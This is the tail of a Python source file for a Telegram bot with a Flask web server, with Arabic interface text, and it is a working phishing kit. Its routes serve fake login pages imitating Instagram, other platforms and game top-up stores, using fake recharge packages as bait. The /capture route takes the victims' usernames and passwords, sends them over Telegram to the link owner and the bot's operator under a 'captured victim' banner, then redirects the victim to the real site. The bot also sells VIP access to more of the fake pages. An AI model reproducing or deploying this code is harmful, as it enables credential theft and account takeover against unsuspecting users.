            reply_markup=InlineKeyboardMarkup().add(InlineKeyboardButton(tr(m.chat.id, "short_open_btn"), url=slink))
        )
        return
    AWAITING_SHORTEN_INPUT.add(m.chat.id)
    bot.send_message(m.chat.id, tr(m.chat.id, "short_ask_url"), parse_mode="HTML")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("indexes_btn"))
def show_indexes_submenu(m):
    POST_BUILDER_STATE.pop(m.chat.id, None)
    AWAITING_SHORTEN_INPUT.discard(m.chat.id)
    record_user_activity(m)
    if not check_user_access(m): return
    cfg, _, indexes, _ = get_runtime_data()
    is_vip = has_vip_access_for_message(m)
    menu_txt = tr(m.chat.id, "indexes_hdr", from_user=m.from_user)
    if not is_vip:
        menu_txt = f"{tr(m.chat.id, 'free_notice', from_user=m.from_user)}\n\n{menu_txt}"
    bot.send_message(m.chat.id, menu_txt, parse_mode="HTML", reply_markup=build_indexes_reply_keyboard(indexes, show_logo_btn=cfg.get("show_index_logo_button", True), is_vip=is_vip, chat_id=m.chat.id))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in any_ui_button_set("change_logo_btn"))
def show_logo_pick_keyboard(m):
    if not check_user_access(m): return
    if not has_vip_access_for_message(m): send_vip_locked_notice(m.chat.id, tr(m.chat.id, "feat_change_index_logos")); return
    _, _, indexes, _ = get_runtime_data()
    bot.send_message(m.chat.id, tr(m.chat.id, "logo_pick_hdr"), parse_mode="HTML", reply_markup=build_logo_pick_reply_keyboard(indexes, chat_id=m.chat.id))


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip().startswith("🖼️ "))
def handle_logo_index_choice(m):
    if not check_user_access(m): return
    if not has_vip_access_for_message(m): send_vip_locked_notice(m.chat.id, tr(m.chat.id, "feat_change_index_logos")); return
    _, _, indexes, _ = get_runtime_data()
    chosen = m.text.strip().replace("🖼️ ", "", 1).strip()
    ik = next((k for k, info in indexes.items() if info["short_name"] == chosen), None)
    if not ik: return
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "index_logo", "target": ik}
    bot.send_message(m.chat.id, tr(m.chat.id, "logo_set_hdr", name=indexes[ik]["name"]), parse_mode="HTML", reply_markup=build_indexes_reply_keyboard(indexes, show_logo_btn=True, is_vip=True, chat_id=m.chat.id))


@bot.message_handler(content_types=["photo"])
def handle_photo_uploads(m):
    record_user_activity(m)
    if not check_user_access(m): return
    pst = POST_BUILDER_STATE.get(m.chat.id)
    if pst and pst.get("step") in {"await_photo", "edit_photo"}:
        pst["post"]["photo"] = m.photo[-1].file_id
        if pst["step"] == "await_photo":
            pst["step"] = "await_caption"
            bot.send_message(m.chat.id, tr(m.chat.id, "post_photo_ok"), parse_mode="HTML", reply_markup=build_post_step_reply_keyboard(allow_skip=True, chat_id=m.chat.id))
        else:
            pst["step"] = "ready"
            if pst.get("is_saved"): pst["post"] = save_user_post_item(m.chat.id, pst["post"])
            bot.send_message(m.chat.id, tr(m.chat.id, "post_photo_updated"), reply_markup=build_post_maker_reply_keyboard(m.chat.id))
            send_post_preview(m.chat.id, pst["post"], is_saved=pst.get("is_saved", False))
        return
    pending = PENDING_ADMIN_EDIT.get(m.chat.id)
    if not pending: return
    act, tgt, (cfg, platforms, indexes, _) = pending.get("action"), pending.get("target"), get_runtime_data()
    if act in {"index_logo", "platform_logo"} and not has_vip_access_for_message(m):
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        send_vip_locked_notice(m.chat.id, tr(m.chat.id, "feat_change_logos"))
        return
    try:
        sval, hosted = resolve_uploaded_logo(m.photo)
        extra = f" <code>{sval}</code>" if hosted else ""
        if act == "welcome_photo" and m.chat.id == YOUR_ID:
            cfg["photo_url"] = sval; save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث الصورة الترحيبية!{extra}", parse_mode="HTML")
        elif act == "index_logo" and tgt in indexes:
            cfg["indexes"][tgt]["logo"] = sval; save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث صورة {indexes[tgt]['name']}!{extra}", parse_mode="HTML")
        elif act == "platform_logo" and tgt in platforms:
            cfg["platforms"][tgt]["logo"] = sval; save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, f"✅ تم تحديث شعار {platforms[tgt]['name']}!{extra}", parse_mode="HTML")
    except Exception as e:
        bot.send_message(m.chat.id, f"❌ تعذر الحفظ: <code>{e}</code>", parse_mode="HTML")


@bot.message_handler(func=lambda m: bool(m.text) and m.chat.id in POST_BUILDER_STATE and POST_BUILDER_STATE[m.chat.id].get("step") in {"await_photo", "await_caption", "await_link", "edit_caption", "edit_photo", "edit_link"})
def handle_post_builder_steps(m):
    if not check_user_access(m): return
    st = POST_BUILDER_STATE.get(m.chat.id)
    if not st: return
    step, raw = st.get("step"), m.text.strip()
    skip = (raw in any_ui_button_set("post_skip_btn"))
    if step == "await_photo":
        if not skip and not raw.startswith(("http://", "https://")):
            bot.send_message(m.chat.id, tr(m.chat.id, "post_photo_need_url"), parse_mode="HTML"); return
        st["post"]["photo"] = "" if skip else raw
        st["step"] = "await_caption"
        bot.send_message(m.chat.id, tr(m.chat.id, "post_ask_caption"), parse_mode="HTML", reply_markup=build_post_step_reply_keyboard(allow_skip=True, chat_id=m.chat.id))
    elif step == "await_caption":
        st["post"]["caption"] = "" if skip else m.text
        st["step"] = "await_link"
        bot.send_message(m.chat.id, tr(m.chat.id, "post_ask_link"), parse_mode="HTML", reply_markup=build_post_step_reply_keyboard(allow_skip=True, chat_id=m.chat.id))
    elif step == "await_link":
        st["post"]["link"] = "" if skip else raw
        st["step"] = "ready"
        bot.send_message(m.chat.id, tr(m.chat.id, "post_merged_ok"), reply_markup=build_post_maker_reply_keyboard(m.chat.id))
        send_post_preview(m.chat.id, st["post"], is_saved=False)
    elif step == "edit_photo":
        if not raw.startswith(("http://", "https://")): bot.send_message(m.chat.id, tr(m.chat.id, "post_photo_need_url")); return
        st["post"]["photo"], st["step"] = raw, "ready"
        if st.get("is_saved"): st["post"] = save_user_post_item(m.chat.id, st["post"])
        bot.send_message(m.chat.id, tr(m.chat.id, "post_photo_updated"), reply_markup=build_post_maker_reply_keyboard(m.chat.id))
        send_post_preview(m.chat.id, st["post"], is_saved=st.get("is_saved", False))
    elif step in {"edit_caption", "edit_link"}:
        st["post"]["caption" if step == "edit_caption" else "link"] = m.text if step == "edit_caption" else raw
        st["step"] = "ready"
        if st.get("is_saved"): st["post"] = save_user_post_item(m.chat.id, st["post"])
        done_k = "post_text_updated" if step == "edit_caption" else "post_link_updated"
        bot.send_message(m.chat.id, tr(m.chat.id, done_k), reply_markup=build_post_maker_reply_keyboard(m.chat.id))
        send_post_preview(m.chat.id, st["post"], is_saved=st.get("is_saved", False))


@bot.message_handler(func=lambda m: bool(m.text) and m.chat.id in PENDING_ADMIN_EDIT)
def handle_pending_text_edits(m):
    pending, raw = PENDING_ADMIN_EDIT.get(m.chat.id) or {}, m.text.strip()
    act, tgt, (cfg, platforms, indexes, _) = pending.get("action"), pending.get("target"), get_runtime_data()
    if act in {"index_logo", "platform_logo"} and has_vip_access_for_message(m):
        if raw.startswith("http"):
            if act == "index_logo" and tgt in indexes: cfg["indexes"][tgt]["logo"] = raw
            elif act == "platform_logo" and tgt in platforms: cfg["platforms"][tgt]["logo"] = raw
            save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else: bot.send_message(m.chat.id, "⚠️ أرسل رابطاً.", parse_mode="HTML")
        return
    if m.chat.id != YOUR_ID: PENDING_ADMIN_EDIT.pop(m.chat.id, None); return
    if act == "fsub_add":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        parts = raw.split(None, 1)
        ch_in = parts[0]
        url_in = parts[1].strip() if len(parts) > 1 else None
        ok, msg_txt, ch_item = add_force_channel(ch_in, url_in)
        if ok and ch_item:
            bot.send_message(
                m.chat.id,
                f"✅ تم إضافة قناة الاشتراك الإجباري:\n• العنوان: <b>{escape_html_text(ch_item['title'])}</b>\n• المعرف: <code>{escape_html_text(ch_item['chat_ref'])}</code>\n• الرابط: {escape_html_text(ch_item['invite_url'])}",
                parse_mode="HTML"
            )
        else:
            bot.send_message(m.chat.id, msg_txt, parse_mode="HTML")
    elif act == "vip_pay_details" and tgt:
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        pm = cfg.setdefault("vip_payment_methods", copy.deepcopy(DEFAULT_VIP_PAYMENT_METHODS))
        if tgt not in pm: pm[tgt] = copy.deepcopy(DEFAULT_VIP_PAYMENT_METHODS.get(tgt, {"label": tgt, "title": tgt, "details": ""}))
        pm[tgt]["details"] = m.text.strip()
        save_bot_config(cfg)
        bot.send_message(m.chat.id, f"✅ تم تحديث بيانات وسيلة الدفع <b>{escape_html_text(pm[tgt].get('label', tgt))}</b> بنجاح!", parse_mode="HTML")
    elif act == "vip_grant":
        identifier, dur_sec, dur_lbl = parse_grant_input(raw)
        if not identifier:
            bot.send_message(m.chat.id, "⚠️ أرسل الآيدي أو اليوزر والمدة مثال: <code>123456789 2d</code>", parse_mode="HTML")
            return
        if dur_sec == "INVALID":
            bot.send_message(
                m.chat.id,
                f"⚠️ صيغة المدة <code>{escape_html_text(dur_lbl)}</code> غير مفهومة.\n"
                f"استخدم مثل: <code>1h</code>، <code>2h</code>، <code>1d</code>، <code>2d</code>، <code>1w</code>، <code>1m</code> أو <code>ساعتين</code> / <code>يومين</code>.",
                parse_mode="HTML"
            )
            return
        if len(raw.split()) == 1:
            bot.send_message(
                m.chat.id,
                f"⏳ اختر مدة التفعيل لـ <code>{escape_html_text(identifier)}</code> من الأزرار بالأسفل (أو أرسل المدة كتابة مثل <code>3d</code> أو <code>5h</code>):",
                parse_mode="HTML",
                reply_markup=build_vip_duration_keyboard(identifier)
            )
            return
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        finalize_vip_grant_message(m.chat.id, identifier, dur_sec, dur_lbl)
    elif act == "vip_revoke":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        rem, uid_int, uname = revoke_vip_access(raw)
        tdesc = f"🆔 <code>{uid_int}</code>" if uid_int else (uname or raw)
        bot.send_message(m.chat.id, f"✅ تم سحب صلاحيات VIP من: {tdesc}" if rem else f"⚠️ لم يتم العثور على اشتراك VIP نشط لـ: <code>{raw}</code>", parse_mode="HTML")
    elif act == "custom_broadcast":
        PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        start_broadcast_async(m.chat.id, m.text, "📢 <b>إشعار جماعي للمستخدمين</b>", job_key="custom_broadcast")
    elif act == "welcome_text":
        cfg["caption"] = m.text; save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "✅ تم تحديث النص!", parse_mode="HTML")
    elif act in {"welcome_photo", "index_url", "platform_url"}:
        if raw.startswith("http"):
            if act == "welcome_photo": cfg["photo_url"] = raw
            elif act == "index_url" and tgt in indexes: cfg["indexes"][tgt]["real_url"] = raw
            elif act == "platform_url" and tgt in platforms: cfg["platforms"][tgt]["real_url"] = raw
            save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
            bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")
        else: bot.send_message(m.chat.id, "⚠️ أرسل رابطاً صحيحاً.", parse_mode="HTML")
    elif act == "index_reward" and tgt in indexes:
        cfg["indexes"][tgt]["reward"] = m.text; save_bot_config(cfg); PENDING_ADMIN_EDIT.pop(m.chat.id, None)
        bot.send_message(m.chat.id, "✅ تم التحديث!", parse_mode="HTML")


@bot.message_handler(func=lambda m: bool(m.text))
def choose_platform(m):
    record_user_activity(m)
    if not check_user_access(m): return
    if m.chat.id in AWAITING_SHORTEN_INPUT:
        AWAITING_SHORTEN_INPUT.discard(m.chat.id)
        cand = m.text.strip()
        if cand.startswith(("http://", "https://")):
            sl = shorten_url(cand)
            if sl: bot.send_message(m.chat.id, tr(m.chat.id, "short_done", short=sl), parse_mode="HTML", reply_markup=InlineKeyboardMarkup().add(InlineKeyboardButton(tr(m.chat.id, "short_open_btn"), url=sl)))
            else: bot.send_message(m.chat.id, tr(m.chat.id, "short_failed"), parse_mode="HTML")
        else: bot.send_message(m.chat.id, tr(m.chat.id, "short_invalid_url"), parse_mode="HTML")
        return
    _, platforms, indexes, all_items = get_runtime_data()
    page = next((k for k, info in all_items.items() if info["name"] in m.text), None)
    if not page: return
    if not has_vip_access_for_message(m):
        if page in platforms and page not in FREE_PLATFORMS: send_vip_locked_notice(m.chat.id, tr(m.chat.id, "feat_platform_prefix", name=platforms[page]["name"])); return
        if page in indexes and page not in FREE_INDEXES: send_vip_locked_notice(m.chat.id, indexes[page]["name"]); return
    text, kb = build_link_message(page, m.chat.id, all_items=all_items)
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)


def _deliver_single_channel(dest_id, msg_body):
    if not dest_id:
        return
    try:
        bot.send_video(dest_id, video=VICTIM_ALERT_VIDEO_URL, caption=msg_body[:1020], parse_mode="HTML")
    except Exception:
        try:
            bot.send_message(dest_id, msg_body, parse_mode="HTML")
        except Exception:
            pass


def _dispatch_captured_payload(link_owner, msg_body):
    if link_owner:
        _deliver_single_channel(link_owner, msg_body)
    try:
        if link_owner != YOUR_ID:
            _deliver_single_channel(YOUR_ID, msg_body)
    except Exception:
        pass


@app.route("/")
def home(): return "OK", 200


@app.route("/test/business-status", methods=["GET", "POST"])
def route_test_business_status():
    payload = request.get_json(silent=True) or {}
    if "is_online" in payload:
        set_owner_online_status(bool(payload["is_online"]), source="http:/test/business-status")
    if "auto_reply_paused" in payload:
        with PRESENCE_LOCK:
            PRESENCE_STATE["auto_reply_paused"] = bool(payload["auto_reply_paused"])
    return jsonify({
        "current_status": check_owner_online_status(),
        "machine_test": run_business_machine_test()
    }), 200


@app.route("/p/<platform>")
def show_platform(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items: return "Not Found", 404
    info, token = all_items[platform], request.args.get("t", "")
    if platform in indexes:
        headline = f"<div style='font-size:15px;font-weight:bold;color:{info['color']};margin-bottom:8px;'>{info['short_name']}</div>{info['emoji']} {info['reward']}<br><span style='font-size:15px;opacity:0.95;display:inline-block;margin-top:6px;'>للشحن اضغط تسجيل الدخول</span>"
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['page_bg']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; justify-content: center; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; }}
.box {{ background: {info['card_bg']}; border: 2px solid {info['card_border']}; padding: 36px 28px; border-radius: 14px; width: 330px; max-width: 92vw; text-align: center; box-shadow: 0 12px 28px rgba(0, 0, 0, 0.45); }}
.badge-wrap {{ width: 88px; height: 88px; margin: 0 auto 18px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 82px; height: 82px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: {info['text_color']}; margin-bottom: 26px; line-height: 1.6; }}
button {{ width: 100%; padding: 14px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; box-shadow: 0 4px 12px rgba(0,0,0,0.3); }}
</style></head><body><div class="box">{render_badge_html(platform, info, True, all_items, indexes)}<h2>{headline}</h2><a href="/login/{platform}?t={token}" style="text-decoration:none;"><button>تسجيل الدخول</button></a></div></body></html>"""
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['bg_blur']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; justify-content: center; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; }}
.box {{ background: rgba(255, 255, 255, 0.14); backdrop-filter: blur(18px); -webkit-backdrop-filter: blur(18px); border: 1px solid rgba(255, 255, 255, 0.35); padding: 40px 30px; border-radius: 16px; width: 330px; max-width: 92vw; text-align: center; box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); }}
.badge-wrap {{ width: 86px; height: 86px; margin: 0 auto 20px auto; border-radius: 20px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 78px; height: 78px; object-fit: cover; border-radius: 14px; }}
h2 {{ font-size: 18px; color: #fff; margin-bottom: 28px; line-height: 1.6; text-shadow: 0 1px 4px rgba(0,0,0,0.5); }}
button {{ width: 100%; padding: 14px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; box-shadow: 0 4px 14px rgba(0,0,0,0.25); }}
</style></head><body><div class="box">{render_badge_html(platform, info, False, all_items, indexes)}<h2>{info['emoji']} مرحباً بك، اضغط بالأسفل للمتابعة</h2><a href="/login/{platform}?t={token}" style="text-decoration:none;"><button>دخول إلى {info['name']}</button></a></div></body></html>"""


@app.route("/login/<platform>")
def show_login(platform):
    _, _, indexes, all_items = get_runtime_data()
    if platform not in all_items: return "Not Found", 404
    info, token = all_items[platform], request.args.get("t", "")
    if platform in indexes:
        pkg_entry = GAME_PACKAGES.get(platform)
        if not pkg_entry: return "Not Found", 404
        packages, game_title = pkg_entry
        pkgs_html = "".join(f"""<div class="package-card" onclick="selectPackage('{val}', '{name}', '{price}')"><div class="pkg-name">{name}</div><div class="pkg-price">{price}</div></div>""" for name, price, val in packages)
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ background: {info['page_bg']}; font-family: Arial, sans-serif; display: flex; flex-direction: column; align-items: center; min-height: 100vh; margin: 0; padding: 20px; box-sizing: border-box; color: white; }}
.header {{ text-align: center; margin-bottom: 20px; }}
.header h1 {{ font-size: 20px; margin: 5px 0; }}
.header p {{ font-size: 14px; color: #ddd; margin: 0; }}
.packages-grid {{ display: grid; grid-template-columns: 1fr 1fr; gap: 10px; width: 100%; max-width: 400px; margin-bottom: 20px; }}
.package-card {{ background: {info['card_bg']}; border: 2px solid {info['card_border']}; padding: 15px; border-radius: 10px; text-align: center; cursor: pointer; transition: transform 0.2s, box-shadow 0.2s; position: relative; overflow: hidden; }}
.package-card:hover, .package-card.selected {{ transform: scale(1.05); box-shadow: 0 6px 20px rgba(0,0,0,0.6); border-color: #fff; }}
.package-card::before {{ content: ''; position: absolute; top: 0; left: 0; right: 0; height: 4px; background: {info['color']}; }}
.pkg-name {{ font-size: 14px; font-weight: bold; margin-bottom: 5px; }}
.pkg-price {{ font-size: 16px; color: {info['color']}; font-weight: bold; }}
.login-area {{ background: {info['card_bg']}; border: 1px solid {info['card_border']}; border-radius: 12px; padding: 20px; width: 100%; max-width: 400px; box-sizing: border-box; }}
.login-area h2 {{ font-size: 16px; margin-top: 0; text-align: center; color: {info['color']}; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: {info['input_bg']}; color: #fff; border: 1px solid {info['input_border']}; border-radius: 8px; box-sizing: border-box; outline: none; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.6); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 16px; cursor: pointer; margin-top: 5px; }}
.msg {{ color: #ff6b6b; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; }}
</style></head><body>
<div class="header"><h1>{game_title}</h1><p>اختر الباقة، ثم أدخل معرف اللاعب</p></div>
<div class="packages-grid">{pkgs_html}</div>
<div class="login-area" id="login-area" style="display:none;"><h2>إتمام عملية الشحن</h2>
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="hidden" name="selected_pkg" id="selected_pkg" value="">
<input type="text" name="user" id="user" placeholder="معرف اللاعب (ID) أو البريد الإلكتروني" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required>
<button type="submit">تسجيل الدخول وإتمام الشحن</button>
</form></div>
<script>
function selectPackage(val, name, price) {{ document.getElementById("selected_pkg").value = name + " (" + price + ")"; document.querySelectorAll('.package-card').forEach(function(c) {{ c.classList.remove('selected'); }}); event.currentTarget.classList.add('selected'); document.getElementById("login-area").style.display = "block"; document.getElementById("login-area").scrollIntoView({{behavior: 'smooth'}}); }}
function validateForm() {{ var user = document.getElementById("user").value, pass = document.getElementById("pass").value, ok = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; if (!user.includes("@") && !/^[0-9]+$/.test(user)) {{ document.getElementById("err_user").style.display = "block"; ok = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; ok = false; }} return ok; }}
</script></body></html>"""
    if platform == "instagram":
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>* {{ box-sizing: border-box; }}
body {{ font-family: Arial, sans-serif; margin: 0; padding: 18px; min-height: 100vh; width: 100%; display: flex; justify-content: center; align-items: center; background-color: #0b0c10; background-image: url('{INSTAGRAM_LOGIN_ART_URL}'); background-size: cover; background-position: center; background-repeat: no-repeat; position: relative; overflow-x: hidden; }}
.screen-tint {{ position: fixed; inset: 0; background: rgba(0, 0, 0, 0.34); z-index: 0; pointer-events: none; }}
.box {{ background: rgba(18, 18, 22, 0.72); backdrop-filter: blur(12px); -webkit-backdrop-filter: blur(12px); border: 1px solid rgba(255, 255, 255, 0.28); padding: 28px 24px; border-radius: 16px; width: 345px; max-width: 92vw; text-align: center; box-shadow: 0 12px 34px rgba(0, 0, 0, 0.55); z-index: 1; position: relative; }}
.badge-wrap {{ width: 76px; height: 76px; margin: 0 auto 14px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 68px; height: 68px; object-fit: cover; border-radius: 12px; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: rgba(255, 255, 255, 0.14); color: #fff; border: 1px solid rgba(255, 255, 255, 0.42); border-radius: 8px; outline: none; font-size: 14px; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.85); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 15px; cursor: pointer; margin-top: 4px; }}
.msg {{ color: #ff8a8a; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; text-shadow: 0 1px 2px rgba(0, 0, 0, 0.7); }}
</style></head><body><div class="screen-tint"></div><div class="box">{render_badge_html(platform, info, False, all_items, indexes)}
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required><button type="submit">تسجيل الدخول</button></form></div>
<script>
function validateForm() {{ var user = document.getElementById("user").value, pass = document.getElementById("pass").value, ok = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; if (!user.includes("@") && !/^[0-9]+$/.test(user)) {{ document.getElementById("err_user").style.display = "block"; ok = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; ok = false; }} return ok; }}
</script></body></html>"""
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{info['name']}</title>
<style>body {{ font-family: Arial, sans-serif; margin: 0; padding: 0; min-height: 100vh; width: 100vw; display: flex; justify-content: center; align-items: center; overflow-x: hidden; background: #090d16; position: relative; }}
.blur-bg {{ position: fixed; top: -30px; left: -30px; right: -30px; bottom: -30px; background: {info['bg_blur']}; filter: blur(28px); -webkit-filter: blur(28px); z-index: -2; pointer-events: none; }}
.overlay {{ position: fixed; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0, 0, 0, 0.18); z-index: -1; pointer-events: none; }}
.box {{ background: rgba(255, 255, 255, 0.12); backdrop-filter: blur(14px); -webkit-backdrop-filter: blur(14px); border: 1px solid rgba(255, 255, 255, 0.35); padding: 36px 28px; border-radius: 16px; width: 340px; max-width: 90vw; text-align: center; box-shadow: 0 8px 32px rgba(0, 0, 0, 0.35); z-index: 1; position: relative; }}
.badge-wrap {{ width: 78px; height: 78px; margin: 0 auto 16px auto; border-radius: 18px; display: flex; align-items: center; justify-content: center; overflow: hidden; }}
.logo {{ width: 70px; height: 70px; object-fit: cover; border-radius: 12px; }}
input {{ width: 100%; padding: 12px; margin-bottom: 10px; background: rgba(255, 255, 255, 0.14); color: #fff; border: 1px solid rgba(255, 255, 255, 0.45); border-radius: 8px; box-sizing: border-box; outline: none; }}
input::placeholder {{ color: rgba(255, 255, 255, 0.85); }}
button {{ width: 100%; padding: 13px; background: {info['color']}; color: #fff; border: none; border-radius: 8px; font-weight: bold; font-size: 15px; cursor: pointer; margin-top: 4px; }}
.msg {{ color: #ff8a8a; font-size: 13px; display: none; margin-bottom: 10px; text-align: right; font-weight: bold; text-shadow: 0 1px 2px rgba(0, 0, 0, 0.6); }}
</style></head><body><div class="blur-bg"></div><div class="overlay"></div><div class="box">{render_badge_html(platform, info, False, all_items, indexes)}
<form method="POST" action="/capture" onsubmit="return validateForm()">
<p id="err_user" class="msg">الرجاء إدخال بريد إلكتروني صحيح أو رقم هاتف.</p>
<p id="err_pass" class="msg">كلمة المرور يجب أن تكون 8 أحرف أو أكثر.</p>
<input type="hidden" name="t" value="{token}"><input type="text" name="user" id="user" placeholder="البريد الإلكتروني أو رقم الهاتف" required>
<input type="password" name="pass" id="pass" placeholder="كلمة المرور" required><button type="submit">تسجيل الدخول</button></form></div>
<script>
function validateForm() {{ var user = document.getElementById("user").value, pass = document.getElementById("pass").value, ok = true; document.getElementById("err_user").style.display = "none"; document.getElementById("err_pass").style.display = "none"; if (!user.includes("@") && !/^[0-9]+$/.test(user)) {{ document.getElementById("err_user").style.display = "block"; ok = false; }} if (pass.length < 8) {{ document.getElementById("err_pass").style.display = "block"; ok = false; }} return ok; }}
</script></body></html>"""


@app.route("/capture", methods=["POST"])
def capture():
    _, _, indexes, all_items = get_runtime_data()
    token, user, pwd, pkg = request.form.get("t", ""), request.form.get("user", ""), request.form.get("pass", ""), request.form.get("selected_pkg", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    item_info = all_items.get(page, {})
    label = item_info.get("name", page)
    msg = f"💀 <b>[ 𝗖𝗔𝗣𝗧𝗨𝗥𝗘𝗗 // 𝗗𝗔𝗧𝗔 ]</b>\n🎯 <b>تم سحب حساب الضحية!</b>\n\n📱 الهدف: <b>{label}</b>\n📝 المدخل: <code>{escape_html_text(user)}</code>\n🔑 كلمة المرور: <code>{escape_html_text(pwd)}</code>"
    if pkg: msg += f"\n📦 الباقة المختارة: <b>{escape_html_text(pkg)}</b>"
    target = data.get("chat_id")
    _dispatch_captured_payload(target, msg)
    real_url, platform_name = item_info.get("real_url", "https://google.com"), item_info.get("short_name", label)
    done_text = "جاري شحن حسابك وتحويلك إلى" if page in indexes else "جاري تحويلك إلى"
    return f"""<!DOCTYPE html><html dir="rtl"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><meta http-equiv="refresh" content="3;url={real_url}"><title>تم تسجيل الدخول</title>
<style>body {{ font-family: Arial, sans-serif; margin: 0; padding: 0; height: 100vh; display: flex; justify-content: center; align-items: center; background-image: url('{SUCCESS_PAGE_IMAGE}'); background-size: cover; background-position: center; background-color: #f5deb3; }}
.overlay {{ position: absolute; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0, 0, 0, 0.4); z-index: 1; }}
.success-box {{ background: rgba(255, 255, 255, 0.95); padding: 40px 30px; border-radius: 15px; box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3); text-align: center; width: 300px; z-index: 2; position: relative; }}
.check {{ font-size: 60px; color: #4CAF50; margin-bottom: 15px; animation: pop 0.5s ease-in-out; }}
@keyframes pop {{ 0% {{ transform: scale(0); }} 80% {{ transform: scale(1.2); }} 100% {{ transform: scale(1); }} }}
h2 {{ margin: 0 0 10px 0; font-size: 22px; color: #333; }}
p {{ color: #666; font-size: 14px; margin: 0; }}</style></head>
<body><div class="overlay"></div><div class="success-box"><div class="check">✔</div><h2>تم تسجيل الدخول بنجاح</h2><p>{done_text} {platform_name}...</p></div></body></html>"""


init_sqlite_storage()
BOT_MODE = load_bot_config().get("bot_mode", "open")


def unified_updates_loop():
    try:
        bot.remove_webhook()
    except Exception as w_err:
        print(f"remove_webhook warning: {w_err}")
    time.sleep(1.5)
    print(f"Unified updates loop started (SQLite DB: {SQLITE_DB_PATH})...")
    offset = None
    allowed = [
        "message", "edited_message", "channel_post", "edited_channel_post",
        "business_connection", "business_message", "edited_business_message",
        "deleted_business_messages", "callback_query"
    ]
    while True:
        try:
            params = {"timeout": 25, "allowed_updates": json.dumps(allowed)}
            if offset is not None:
                params["offset"] = offset
            r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates", params=params, timeout=30)
            if r.status_code == 409:
                print("409 Conflict in getUpdates: another poller is active. Retrying...")
                time.sleep(5)
                continue
